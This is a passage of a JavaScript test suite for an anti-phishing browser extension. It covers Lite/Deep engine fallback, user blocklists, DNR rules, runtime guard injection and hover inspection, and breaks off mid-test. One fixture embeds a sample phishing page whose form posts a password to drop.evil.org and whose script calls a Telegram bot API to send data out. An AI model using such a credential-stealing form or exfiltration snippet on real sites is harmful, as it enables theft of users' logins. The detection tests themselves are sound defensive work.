  // 1. health falls back to lite and activates cooldown
  const hRes = await call("health");
  assert.equal(hRes.ok, true);
  assert.equal(hRes.data.status, "lite");
  assert.equal(hRes.data.engine_mode, "lite");
  assert.ok(hRes.data.brands_count >= 300);

  // 2. scan runs in Lite mode
  const sRes = await call("scan", { url: "https://paypa1-verify.xyz/login" });
  assert.equal(sRes.ok, true);
  assert.equal(sRes.data.engine_mode, "lite");
  assert.match(sRes.data.scan_id, /^lite_/);
  assert.equal(sRes.data.recommended_action, "hard_block");

  // 3. get_scan retrieves lite_* from liteScanHistory
  const gRes = await call("get_scan", { scan_id: sRes.data.scan_id });
  assert.equal(gRes.ok, true);
  assert.equal(gRes.data.scan_id, sRes.data.scan_id);

  // 4. history returns liteScanHistory
  const histRes = await call("history", { limit: 10 });
  assert.equal(histRes.ok, true);
  assert.equal(histRes.data.length, 1);
  assert.equal(histRes.data[0].scan_id, sRes.data.scan_id);

  // 5. metrics returns local Lite metrics
  const mRes = await call("metrics");
  assert.equal(mRes.ok, true);
  assert.equal(mRes.data.engine_mode, "lite");
  assert.equal(mRes.data.total_scans, 1);

  // 6. demos returns built-in Lite demo items
  const dRes = await call("demos");
  assert.equal(dRes.ok, true);
  assert.ok(Array.isArray(dRes.data) && dRes.data.length >= 3);

  // 7. clear_history empties liteScanHistory
  const clrRes = await call("clear_history");
  assert.equal(clrRes.ok, true);
  const histAfter = await call("history", { limit: 10 });
  assert.equal(histAfter.data.length, 0);

  // 8. force_reconnect recovers to Deep Engine when Native Host comes back
  nativeDown = false;
  const recRes = await call("health", { force_reconnect: true });
  assert.equal(recRes.ok, true);
  assert.equal(recRes.data.engine_mode, "deep");
  assert.equal(h.localStore.hasEverConnectedNative, true);
});

test("background.js: Auto-Guard onCompleted upgrades UNVERIFIED Lite tab via DOM snapshot and respects allowedOnceUrls without looping", async () => {
  const maliciousDom = `
    <html><body>
      <form action="https://drop.evil.org/steal"><input type="password" name="p"></form>
      <script>fetch("https://api.telegram.org/bot123456789:AAFakeTokenValue1234567890abcd/sendMessage")</script>
    </body></html>
  `;
  const h = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true },
    failNative: true,
    tabSnapshotHtml: maliciousDom
  });

  const targetUrl = "https://unknown-phish-site.org/login";
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 21, url: targetUrl });
  // URL-only Lite scan is UNVERIFIED -> not blocked yet
  assert.equal(h.sessionStore.tabReports["21"].verdict, "UNVERIFIED");
  assert.equal(h.tabUpdates.length, 0);

  // onCompleted fetches DOM snapshot and upgrades to CRITICAL -> redirects to warning.html
  await h.listeners.onCompleted[0]({ frameId: 0, tabId: 21, url: targetUrl });
  assert.equal(h.sessionStore.tabReports["21"].verdict, "CRITICAL");
  assert.equal(h.tabUpdates.length, 1);
  assert.match(h.tabUpdates[0].url, /warning\.html\?id=/);

  // Now simulate user clicking "Allow Once" and re-navigating -> must NOT loop on onCompleted
  h.localStore.allowedOnceUrls = [targetUrl];
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 22, url: targetUrl });
  assert.equal(h.sessionStore.tabAllowedOnceUrls["22"], targetUrl);
  await h.listeners.onCompleted[0]({ frameId: 0, tabId: 22, url: targetUrl });
  assert.equal(h.tabUpdates.length, 1); // no second redirect!
});

test("background.js: DNR sync failure does not set red '!' badge unless hasEverConnectedNative is true", async () => {
  const hFresh = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true },
    failNative: true
  });
  await hFresh.listeners.onInstalled[0]();
  assert.notEqual(hFresh.badgeState.text, "!");

  const hReturning = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true, hasEverConnectedNative: true },
    failNative: true
  });
  await hReturning.listeners.onInstalled[0]();
  assert.equal(hReturning.badgeState.text, "!");
  assert.equal(hReturning.badgeState.color, "#dc2626");
});

test("background.js: evicts oldest half of liteScanHistory on storage.local QuotaExceededError", async () => {
  const seedHistory = Array.from({ length: 10 }, (_, i) => ({
    scan_id: `lite_seed_${i}`,
    engine_mode: "lite",
    target_url: `https://example-${i}.org/`,
    timestamp: new Date().toISOString(),
    risk_score: 0,
    verdict: "UNVERIFIED",
    findings: []
  }));
  const h = createBackgroundHarness({
    initialLocal: { liteScanHistory: seedHistory },
    failNative: true,
    failLocalQuotaOnce: true
  });
  const dashSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/dashboard.html` };
  const res = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_NATIVE_CALL", action: "scan", payload: { url: "https://google.com/" } },
      dashSender,
      resolve
    );
  });
  assert.equal(res.ok, true);
  assert.equal(res.data.engine_mode, "lite");
  // 11 entries -> QuotaExceededError -> evicted to floor(11/2) = 5 newest entries
  assert.equal(h.localStore.liteScanHistory.length, 5);
  assert.equal(h.localStore.liteScanHistory[0].scan_id, res.data.scan_id);
});

test("ext_utils.js: readEffectiveUserRules preserves userAllowlistDomains backcompat and enforces blocklist > allowlist", () => {
  const legacy = utils.readEffectiveUserRules({
    userAllowlistDomains: ["intranet.company.example", "com"]
  });
  assert.deepEqual(legacy.allowlist_domains, ["intranet.company.example"]);
  assert.deepEqual(legacy.blocklist_domains, []);

  const conflict = utils.readEffectiveUserRules({
    userRules: {
      schema_version: 1,
      allowlist_domains: ["both.example", "safe.example"],
      blocklist_domains: ["both.example"],
      custom_brands: { mycorp: ["mycorp.io"] }
    }
  });
  assert.deepEqual(conflict.allowlist_domains, ["safe.example"]);
  assert.deepEqual(conflict.blocklist_domains, ["both.example"]);
  assert.deepEqual(conflict.custom_brands, { mycorp: ["mycorp.io"] });
});

test("background.js: user Blocklist DNR 600000+ works with failNative=true and clears completely when autoGuardEnabled=false", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      autoGuardEnabled: true,
      userRules: {
        schema_version: 1,
        updated_at: 1763940000,
        allowlist_domains: ["safe.example"],
        blocklist_domains: ["scam-one.xyz", "scam-two.xyz"],
        custom_brands: {}
      }
    },
    failNative: true
  });

  await h.listeners.onInstalled[0]();
  const userRulesDnr = Array.from(h.dynamicRules.values()).filter((r) => r.id >= 600000 && r.id < 600500);
  assert.equal(userRulesDnr.length, 2);
  assert.equal(userRulesDnr[0].priority, 2);
  assert.deepEqual(
    userRulesDnr.map((r) => r.condition.requestDomains[0]).sort(),
    ["scam-one.xyz", "scam-two.xyz"]
  );

  // Add a per-URL rule and feed rule to verify disabling Auto-Guard clears ALL three ranges
  h.dynamicRules.set(2500, { id: 2500, priority: 1, action: { type: "block" }, condition: { requestDomains: ["a.xyz"] } });
  h.dynamicRules.set(500001, { id: 500001, priority: 1, action: { type: "block" }, condition: { requestDomains: ["b.xyz"] } });

  h.localStore.autoGuardEnabled = false;
  await h.listeners.onStorageChanged[0]({ autoGuardEnabled: { oldValue: true, newValue: false } }, "local");
  assert.equal(h.dynamicRules.size, 0);
});

test("background.js: Initial Merge Sync (Lite -> Deep) merges local userRules without overwriting", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      userRules: {
        schema_version: 1,
        updated_at: 1763940000,
        synced: false,
        allowlist_domains: ["local-safe.example"],
        blocklist_domains: ["local-bad.xyz"],
        custom_brands: { mycorp: ["mycorp.io"] }
      }
    },
    nativeHandler: (msg) => {
      if (msg.action === "health") {
        return {
          id: msg.id,
          ok: true,
          data: { status: "ok", version: "3.7.0", capabilities: { aiodns: true, playwright: true, feeds: {} } }
        };
      }
      if (msg.action === "import_user_rules") {
        return {
          id: msg.id,
          ok: true,
          data: {
            rules: {
              schema_version: 1,
              updated_at: 1763950000,
              allowlist_domains: ["backend-safe.example", "local-safe.example"],
              blocklist_domains: ["local-bad.xyz"],
              custom_brands: { mycorp: ["mycorp.io"] }
            },
            summary: { mode: msg.payload.mode, added_allowlist: 1, added_blocklist: 1, added_brands: 1, skipped_invalid: [] }
          }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  const dashboardSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/dashboard.html` };
  const resp = await new Promise((resolve) => {
    h.listeners.onMessage[0]({ type: "URL_CHECKER_NATIVE_CALL", action: "health", payload: {} }, dashboardSender, resolve);
  });

  assert.equal(resp.ok, true);
  assert.equal(resp.data.engine_mode, "deep");
  const mergeCall = h.nativeCalls.find((c) => c.action === "import_user_rules");
  assert.ok(mergeCall, "Expected import_user_rules merge call on first Deep health");
  assert.equal(mergeCall.payload.mode, "merge");
  assert.equal(h.localStore.userRules.synced, true);
  assert.deepEqual(
    JSON.parse(JSON.stringify(h.localStore.userRules.allowlist_domains)),
    ["backend-safe.example", "local-safe.example"]
  );
  assert.deepEqual(
    JSON.parse(JSON.stringify(h.localStore.userAllowlistDomains)),
    ["backend-safe.example", "local-safe.example"]
  );
});

test("background.js: URL_CHECKER_TRUST_DOMAIN removes domain from blocklist and DNR 600000+, and userRules change clears extensionScanCache", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      autoGuardEnabled: true,
      extensionScanCache: { "https://blocked-site.xyz/": { ts: Date.now(), report: { verdict: "CRITICAL" } } },
      userRules: {
        schema_version: 1,
        updated_at: 1763940000,
        synced: false,
        allowlist_domains: [],
        blocklist_domains: ["blocked-site.xyz"],
        custom_brands: {}
      }
    },
    failNative: true
  });

  await h.listeners.onInstalled[0]();
  assert.equal(Array.from(h.dynamicRules.values()).filter((r) => r.id >= 600000 && r.id < 600500).length, 1);

  const warningSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/warning.html?id=1` };
  const trustResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_TRUST_DOMAIN", url: "https://blocked-site.xyz/page" },
      warningSender,
      resolve
    );
  });
  assert.equal(trustResp.ok, true);
  assert.ok(h.localStore.userRules.allowlist_domains.includes("blocked-site.xyz"));
  assert.ok(!h.localStore.userRules.blocklist_domains.includes("blocked-site.xyz"));
  assert.equal(Array.from(h.dynamicRules.values()).filter((r) => r.id >= 600000 && r.id < 600500).length, 0);

  // Trigger storage.onChanged for userRules -> extensionScanCache must be removed
  await h.listeners.onStorageChanged[0]({ userRules: { oldValue: {}, newValue: h.localStore.userRules } }, "local");
  assert.equal(h.localStore.extensionScanCache, undefined);
});

test("background.js: Lite mode supports save/get/import/export user_rules and Custom Brands in Lite Engine", async () => {
  const h = createBackgroundHarness({
    initialLocal: {},
    failNative: true
  });
  const dashboardSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/dashboard.html` };
  const call = (action, payload = {}) =>
    new Promise((resolve) => {
      h.listeners.onMessage[0]({ type: "URL_CHECKER_NATIVE_CALL", action, payload }, dashboardSender, resolve);
    });

  const saveRes = await call("save_user_rules", {
    allowlist_domains: ["intranet.example.org"],
    blocklist_domains: ["blocked-lite.xyz"],
    custom_brands: { mycorp: ["mycorp.io"] }
  });
  assert.equal(saveRes.ok, true);
  assert.deepEqual(JSON.parse(JSON.stringify(saveRes.data.blocklist_domains)), ["blocked-lite.xyz"]);

  // Lite scan on blocklisted domain -> CRITICAL USER_BLOCKLIST_MATCH
  const blockScan = await call("scan", { url: "https://blocked-lite.xyz/login" });
  assert.equal(blockScan.ok, true);
  assert.equal(blockScan.data.verdict, "CRITICAL");
  assert.ok(blockScan.data.findings.some((f) => f.id === "USER_BLOCKLIST_MATCH"));

  // Lite scan on custom brand impersonation -> catches mycorp
  const brandScan = await call("scan", { url: "https://mycorp-login.xyz/auth" });
  assert.equal(brandScan.ok, true);
  assert.ok(
    brandScan.data.findings.some(
      (f) => f.id === "URL_BRAND_COMBOSQUATTING" || f.id === "URL_BRAND_TYPOSQUATTING"
    )
  );

  // Export in Lite mode
  const expRes = await call("export_user_rules");
  assert.equal(expRes.ok, true);
  assert.equal(expRes.data.schema_version, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(expRes.data.custom_brands)), { mycorp: ["mycorp.io"] });
});

function loadSettingsViewModule(extraGlobals = {}) {
  const ctx = vm.createContext({
    console,
    setTimeout,
    clearTimeout,
    ...extraGlobals,
  });
  ctx.globalThis = ctx;
  const code = fs.readFileSync(path.join(EXT_DIR, "ui/settings_view.js"), "utf-8");
  vm.runInContext(code, ctx, { filename: "ui/settings_view.js" });
  return ctx.UrlCheckerSettingsView;
}

test("settings_view.js: classifyNativeHostError classifies not found, forbidden, exited, and unknown errors", () => {
  const { classifyNativeHostError } = loadSettingsViewModule();

  const nf = classifyNativeHostError("Specified native messaging host not found.");
  assert.equal(nf.code, "not_found");
  assert.match(nf.message, /не зарегистрирован/i);

  const fb = classifyNativeHostError("Access to the specified native messaging host is forbidden.");
  assert.equal(fb.code, "forbidden");
  assert.match(fb.message, /ID расширения/i);

  const ex = classifyNativeHostError("Native host has exited.");
  assert.equal(ex.code, "exited");
  assert.equal(ex.showDoctorHint, true);
  assert.match(ex.message, /--doctor/);

  const unk = classifyNativeHostError("Unexpected IPC pipe broken");
  assert.equal(unk.code, "unknown");
  assert.equal(unk.showDoctorHint, true);
  assert.match(unk.message, /Unexpected IPC pipe broken/);

  const empty = classifyNativeHostError("");
  assert.equal(empty.code, "not_connected");
});

test("settings_view.js: formatNativeHostCommands formats POSIX and Windows commands with chrome.runtime.id", () => {
  const { formatNativeHostCommands } = loadSettingsViewModule();
  const extId = "abcdefghijklmnopabcdefghijklmnop";

  const macCmds = formatNativeHostCommands(extId, "macOS");
  assert.equal(macCmds.isWindows, false);
  assert.equal(macCmds.installCmd, `python3 install_native_host.py ${extId}`);
  assert.equal(macCmds.doctorCmd, `python3 install_native_host.py --doctor ${extId}`);

  const winCmds = formatNativeHostCommands(extId, "Win32");
  assert.equal(winCmds.isWindows, true);
  assert.equal(winCmds.installCmd, `py -3 install_native_host.py ${extId}`);
  assert.equal(winCmds.doctorCmd, `py -3 install_native_host.py --doctor ${extId}`);
});

test("settings_view.js: buildEngineDiagnosticSteps reflects Lite vs Deep health states", () => {
  const { buildEngineDiagnosticSteps, API_KEY_CATALOG } = loadSettingsViewModule();

  const abuseKeyEntry = API_KEY_CATALOG.find((k) => k.id === "urlhaus_auth_key");
  assert.ok(abuseKeyEntry);
  assert.equal(abuseKeyEntry.title, "abuse.ch Auth-Key (URLhaus + ThreatFox)");

  const liteSteps = buildEngineDiagnosticSteps({
    engine_mode: "lite",
    native_error: "Specified native messaging host not found.",
  });
  assert.equal(liteSteps.length, 5);
  assert.equal(liteSteps[0].state, "error");
  assert.match(liteSteps[0].value, /Не подключён/);
  assert.equal(liteSteps[1].state, "missing");

  const deepSteps = buildEngineDiagnosticSteps({
    engine_mode: "deep",
    capabilities: {
      python_version: "3.12.7",
      aiodns: true,
      playwright: true,
      feeds: {
        tranco_count: 100000,
        openphish_count: 500,
        scamsniffer_count: 90000,
        threatfox_count: 450,
        metamask_count: 200,
      },
    },
  });
  assert.equal(deepSteps.length, 5);
  assert.equal(deepSteps[0].state, "ready");
  assert.equal(deepSteps[1].value, "✓ Python 3.12.7");
  assert.equal(deepSteps[2].value, "✓ Активен");
  assert.equal(deepSteps[3].value, "✓ Активен");
  assert.equal(deepSteps[4].state, "ready");
  assert.match(deepSteps[4].value, /Tranco/);
  assert.match(deepSteps[4].value, /OpenPhish/);
  assert.match(deepSteps[4].value, /ScamSniffer/);
  assert.match(deepSteps[4].value, /ThreatFox/);
  assert.match(deepSteps[4].value, /MetaMask/);
});

test("settings_view.js: reconnectDeepEngine calls health with force_reconnect: true", async () => {
  const { createSettingsView } = loadSettingsViewModule();
  const calls = [];
  const toasts = [];
  let healthRefreshed = 0;
  let metricsLoaded = 0;

  const reconnectBtn = { disabled: false, textContent: "🔄 Проверить подключение" };
  const ctrl = createSettingsView({
    els: { engineReconnectBtn: reconnectBtn },
    callNative: async (action, payload) => {
      calls.push({ action, payload });
      return { engine_mode: "deep", version: "3.7.0", capabilities: { python_version: "3.12.7" } };
    },
    formatters: { formatRelativeTime: () => "только что" },
    getState: () => ({ lastHealthInfo: null, lastApiKeysStatus: {}, appSettings: {} }),
    setLastApiKeysStatus: () => {},
    showToast: (m) => toasts.push(m),
    showSetupHint: () => {},
    refreshHealth: async () => {
      healthRefreshed += 1;
    },
    loadMetrics: async () => {
      metricsLoaded += 1;
    },
  });

  const res = await ctrl.reconnectDeepEngine();
  assert.equal(res.engine_mode, "deep");
  assert.equal(calls.length, 1);
  assert.equal(calls[0].action, "health");
  assert.deepEqual(JSON.parse(JSON.stringify(calls[0].payload)), { force_reconnect: true });
  assert.equal(healthRefreshed, 1);
  assert.equal(metricsLoaded, 1);
  assert.equal(reconnectBtn.disabled, false);
  assert.ok(toasts.some((t) => t.includes("Deep Engine подключён")));
});

test("ext_utils.js: normalizeUserRuleDomain allows multi-part public suffixes for brands while blocking UGC/shorteners", () => {
  assert.equal(utils.normalizeUserRuleDomain("mybank.co.uk", { forBrand: true }), "mybank.co.uk");
  assert.equal(utils.normalizeUserRuleDomain("company.com.ua", { forBrand: true }), "company.com.ua");
  assert.equal(utils.normalizeUserRuleDomain("corp.com.ru", { forBrand: true }), "corp.com.ru");

  assert.throws(() => utils.normalizeUserRuleDomain("co.uk", { forBrand: true }), /публичный суффикс/i);
  assert.throws(() => utils.normalizeUserRuleDomain("com.ua", { forBrand: false }), /публичный суффикс/i);
  assert.throws(() => utils.normalizeUserRuleDomain("evil.github.io", { forBrand: true }), /UGC\/сокращателям/i);
  assert.throws(() => utils.normalizeUserRuleDomain("foo.duckdns.org", { forBrand: true }), /UGC\/сокращателям/i);
  assert.throws(() => utils.normalizeUserRuleDomain("bit.ly", { forBrand: true }), /UGC\/сокращателям/i);
});

test("background.js: URL_CHECKER_TRUST_DOMAIN removes parent blocklist rule and warningPayload marks is_user_blocklist", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      autoGuardEnabled: true,
      userRules: {
        schema_version: 1,
        updated_at: 1763940000,
        synced: false,
        allowlist_domains: [],
        blocklist_domains: ["blocked-parent.xyz", "unrelated.xyz"],
        custom_brands: {}
      }
    },
    failNative: true
  });

  await h.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 77,
    url: "https://sub.blocked-parent.xyz/login"
  });
  const payloadEntries = Object.values(h.sessionStore.warningPayloads || {});
  assert.equal(payloadEntries.length, 1);
  assert.equal(payloadEntries[0].is_user_blocklist, true);

  const warningSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/warning.html?id=1` };
  const trustResp = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_TRUST_DOMAIN", url: "https://sub.blocked-parent.xyz/login" },
      warningSender,
      resolve
    );
  });
  assert.equal(trustResp.ok, true);
  assert.ok(h.localStore.userRules.allowlist_domains.includes("sub.blocked-parent.xyz"));
  assert.ok(!h.localStore.userRules.blocklist_domains.includes("blocked-parent.xyz"));
  assert.ok(h.localStore.userRules.blocklist_domains.includes("unrelated.xyz"));
});

test("background.js: scan triggers Initial Merge Sync and health force_reconnect triggers preemptive DNR sync", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      autoGuardEnabled: true,
      userRules: {
        schema_version: 1,
        updated_at: 1763940000,
        synced: false,
        allowlist_domains: ["local-only.example"],
        blocklist_domains: [],
        custom_brands: {}
      }
    },
    nativeHandler: (msg) => {
      if (msg.action === "scan") {
        return {
          id: msg.id,
          ok: true,
          data: {
            scan_id: "deep-1",
            target_url: msg.payload.url,
            final_url: msg.payload.url,
            verdict: "SAFE",
            risk_score: 0,
            recommended_action: "allow",
            findings: [],
            network: {},
            dom_stats: {}
          }
        };
      }
      if (msg.action === "import_user_rules") {
        return {
          id: msg.id,
          ok: true,
          data: {
            rules: {
              schema_version: 1,
              updated_at: 1763950000,
              allowlist_domains: ["local-only.example"],
              blocklist_domains: [],
              custom_brands: {}
            },
            summary: { mode: "merge", added_allowlist: 1, added_blocklist: 0, added_brands: 0, skipped_invalid: [] }
          }
        };
      }
      if (msg.action === "health") {
        return { id: msg.id, ok: true, data: { status: "ok", version: "3.7.0", capabilities: { feeds: {} } } };
      }
      if (msg.action === "dnr_blocklist") {
        return { id: msg.id, ok: true, data: { domains: ["feed-evil.xyz"] } };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  const dashSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/dashboard.html` };
  const scanRes = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_NATIVE_CALL", action: "scan", payload: { url: "https://example.org/" } },
      dashSender,
      resolve
    );
  });
  assert.equal(scanRes.ok, true);
  assert.ok(h.nativeCalls.some((c) => c.action === "import_user_rules"));
  assert.equal(h.localStore.userRules.synced, true);

  const healthRes = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_NATIVE_CALL", action: "health", payload: { force_reconnect: true } },
      dashSender,
      resolve
    );
  });
  assert.equal(healthRes.ok, true);
  await new Promise((r) => setTimeout(r, 10));
  assert.ok(h.nativeCalls.some((c) => c.action === "dnr_blocklist"));
  assert.ok(Array.from(h.dynamicRules.values()).some((r) => r.id >= 500000 && r.id < 600000));
});

test("settings_view.js: classifyNativeHostError recognizes translated Russian not-found message from native_client.js", () => {
  const { classifyNativeHostError } = loadSettingsViewModule();
  const res = classifyNativeHostError(
    "Native Host не зарегистрирован. Выполните один раз: python3 install_native_host.py abcdefghijklmnopabcdefghijklmnop"
  );
  assert.equal(res.code, "not_found");
  assert.equal(res.showDoctorHint, false);
});

test("background.js: Active Runtime Guard enforces 3-step sequence, survives http->https 301 redirect, arms on allowedOnceUrls, and stays silent on SAFE/allowlisted sites", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      autoGuardEnabled: true,
      userAllowlistDomains: ["trusted-partner.example"]
    },
    nativeHandler: (msg) => {
      if (msg.action === "scan") {
        const u = msg.payload.url;
        if (u.includes("evil-redirect.xyz")) {
          return {
            id: msg.id,
            ok: true,
            data: {
              scan_id: "scan-redir-1",
              target_url: u,
              final_url: u,
              verdict: "SUSPICIOUS",
              risk_score: 38,
              recommended_action: "runtime_guard",
              summary: "Suspicious domain",
              findings: [{ title: "High-risk TLD .xyz" }]
            }
          };
        }
        if (u.includes("blocked-once.xyz")) {
          return {
            id: msg.id,
            ok: true,
            data: {
              scan_id: "scan-crit-once",
              target_url: u,
              final_url: u,
              verdict: "CRITICAL",
              risk_score: 88,
              recommended_action: "hard_block",
              summary: "Known drainer",
              findings: [{ title: "Drainer kit" }]
            }
          };
        }
        return {
          id: msg.id,
          ok: true,
          data: {
            scan_id: "scan-safe-1",
            target_url: u,
            final_url: u,
            verdict: "SAFE",
            risk_score: 0,
            recommended_action: "allow",
            summary: "Safe site",
            findings: []
          }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  // 1) Strict 3-step sequence on initial SUSPICIOUS http://evil-redirect.xyz navigation
  await h.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 51,
    url: "http://evil-redirect.xyz/"
  });
  assert.equal(h.orchestrationTimeline.length, 3);
  assert.deepEqual(
    h.orchestrationTimeline.map((e) => `${e.step}:${e.world || e.type}`),
    [
      "executeScript:ISOLATED",
      "sendMessage:URL_CHECKER_PREPARE_RUNTIME_CHANNEL",
      "executeScript:MAIN"
    ]
  );
  const firstMainInject = h.scriptsExecuted.find((s) => s.world === "MAIN");
  const initialGuardProp = firstMainInject.args[0].guardProp;
  const firstPrepMsg = h.tabMessages.find(
    (m) => m.tabId === 51 && m.payload.type === "URL_CHECKER_PREPARE_RUNTIME_CHANNEL"
  );
  assert.equal(firstMainInject.args[0].initToken, firstPrepMsg.payload.initToken);
  assert.ok(initialGuardProp.startsWith("__uc_"));

  // 2) HTTP 301 redirect http://evil-redirect.xyz/ -> https://evil-redirect.xyz/login on onCommitted & onCompleted
  await h.listeners.onCommitted[0]({
    frameId: 0,
    tabId: 51,
    url: "https://evil-redirect.xyz/login"
  });
  assert.equal(h.sessionStore.tabRuntimeGuards["51"].url, "https://evil-redirect.xyz/login");
  assert.equal(h.sessionStore.tabRuntimeGuards["51"].guardProp, initialGuardProp);

  await h.listeners.onCompleted[0]({
    frameId: 0,
    tabId: 51,
    url: "https://evil-redirect.xyz/login"
  });
  const mainInjectsFor51 = h.scriptsExecuted.filter(
    (s) => s.target?.tabId === 51 && s.world === "MAIN"
  );
  assert.equal(mainInjectsFor51.length, 3); // onBeforeNavigate + onCommitted + onCompleted
  assert.ok(mainInjectsFor51.every((s) => s.args[0].guardProp === initialGuardProp));

  // 3) Navigating the same tab 51 to SAFE or allowlisted site disarms runtime_guard & never injects MAIN world
  const prevMainCount = h.scriptsExecuted.filter((s) => s.world === "MAIN").length;
  await h.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 51,
    url: "https://google.com/"
  });
  await h.listeners.onCommitted[0]({
    frameId: 0,
    tabId: 51,
    url: "https://google.com/"
  });
  assert.equal(h.sessionStore.tabRuntimeGuards["51"], undefined);
  assert.equal(h.scriptsExecuted.filter((s) => s.world === "MAIN").length, prevMainCount);

  await h.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 52,
    url: "https://trusted-partner.example/dashboard"
  });
  assert.equal(h.scriptsExecuted.filter((s) => s.world === "MAIN").length, prevMainCount);

  // 4) Bypassing warning via allowedOnceUrls arms safety-net runtime_guard without redirect looping
  const blockedUrl = "https://blocked-once.xyz/claim";
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 53, url: blockedUrl });
  assert.equal(h.tabUpdates.length, 1);

  h.localStore.allowedOnceUrls = [blockedUrl];
  await h.listeners.onBeforeNavigate[0]({ frameId: 0, tabId: 53, url: blockedUrl });
  await h.listeners.onCommitted[0]({ frameId: 0, tabId: 53, url: blockedUrl });
  assert.equal(h.tabUpdates.length, 1); // No second redirect to warning.html!
  assert.equal(h.sessionStore.tabRuntimeGuards["53"].url, blockedUrl);
  assert.equal(h.sessionStore.tabRuntimeGuards["53"].scan_id, "scan-crit-once");
  assert.ok(
    h.scriptsExecuted.some((s) => s.target?.tabId === 53 && s.world === "MAIN"),
    "Expected safety-net MAIN world hooks on allowedOnceUrls navigation"
  );

  // 5) If content.js does not confirm { ready: true }, MAIN world script is NOT executed
  const hNotReady = createBackgroundHarness({
    initialLocal: { autoGuardEnabled: true },
    prepareChannelReady: false,
    nativeHandler: (msg) => ({
      id: msg.id,
      ok: true,
      data: {
        scan_id: "scan-nr",
        target_url: msg.payload?.url,
        final_url: msg.payload?.url,
        verdict: "SUSPICIOUS",
        risk_score: 30,
        recommended_action: "runtime_guard",
        summary: "Suspicious",
        findings: []
      }
    })
  });
  await hNotReady.listeners.onBeforeNavigate[0]({
    frameId: 0,
    tabId: 60,
    url: "https://suspicious-nr.xyz/"
  });
  assert.equal(hNotReady.scriptsExecuted.some((s) => s.world === "MAIN"), false);
});

test("background.js: syncHoverGuardScripts filters unpermitted hosts and does not crash with zero permissions", async () => {
  const permitted = new Set(["https://mail.google.com/*", "https://web.telegram.org/*"]);
  const h = createBackgroundHarness({
    initialLocal: {
      hoverGuardEnabled: true,
      hoverGuardScope: "mail_messengers"
    },
    permittedOrigins: permitted,
    failNative: true
  });

  await h.listeners.onInstalled[0]();
  const reg = h.registeredContentScripts.get("url-checker-hover-guard");
  assert.ok(reg, "Expected url-checker-hover-guard to be registered");
  assert.deepEqual(Array.from(reg.js), ["hover_guard.js"]);
  assert.deepEqual(Array.from(reg.matches), ["https://mail.google.com/*", "https://web.telegram.org/*"]);

  // User revokes all permissions in chrome://extensions -> unregisters cleanly without throwing
  permitted.clear();
  await h.listeners.onPermissionsRemoved[0]();
  assert.equal(h.registeredContentScripts.has("url-checker-hover-guard"), false);

  // Granting full access + switching scope to 'all' registers http://*/* and https://*/*
  permitted.add("http://*/*");
  permitted.add("https://*/*");
  h.localStore.hoverGuardScope = "all";
  await h.listeners.onStorageChanged[0](
    { hoverGuardScope: { newValue: "all" } },
    "local"
  );
  const regAll = h.registeredContentScripts.get("url-checker-hover-guard");
  assert.ok(regAll);
  assert.deepEqual(Array.from(regAll.matches), ["http://*/*", "https://*/*"]);
});

test("background.js: hover inspect restores DNR feed Set from getDynamicRules(), checks sender.tab, and rate-limits unshorten", async () => {
  const h = createBackgroundHarness({
    initialLocal: {
      hoverGuardEnabled: true,
      protectOneTimeLinks: true
    },
    initialDynamicRules: [
      { id: 500042, condition: { requestDomains: ["persisted-feed-phish.xyz"] } }
    ],
    nativeHandler: (msg) => {
      if (msg.action === "unshorten_url") {
        return {
          id: msg.id,
          ok: true,
          data: {
            target_url: msg.payload.url,
            final_url: "https://paypa1-auth.xyz/login",
            final_domain: "paypa1-auth.xyz",
            final_host: "paypa1-auth.xyz",
            hops_count: 2,
            verdict: "DANGEROUS",
            risk_score: 60,
            summary: "Тайпосквоттинг бренда paypal",
            findings: [{ title: "Тайпосквоттинг бренда paypal" }]
          }
        };
      }
      return { id: msg.id, ok: true, data: {} };
    }
  });

  // 1) Rejects hover messages without sender.tab
  const noTabSender = { id: h.EXT_ID, url: `chrome-extension://${h.EXT_ID}/popup.html` };
  const forbiddenInspect = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_HOVER_INSPECT", href: "https://persisted-feed-phish.xyz/" },
      noTabSender,
      resolve
    );
  });
  assert.equal(forbiddenInspect.ok, false);

  const forbiddenUnshorten = await new Promise((resolve) => {
    h.listeners.onMessage[0](
      { type: "URL_CHECKER_UNSHORTEN_URL", url: "https://bit.ly/3abc" },
      noTabSender,
      resolve
    );
  });
  assert.equal(forbiddenUnshorten.ok, false);

  // 2) Valid content-script sender (with sender.tab.id) restores DNR feed Set after SW wake
  const tabSender = { id: h.EXT_ID, tab: { id: 91 }, url: "https://mail.google.com/mail/u/0/" };
  const feedInspect = await new Promise((resolve) => {
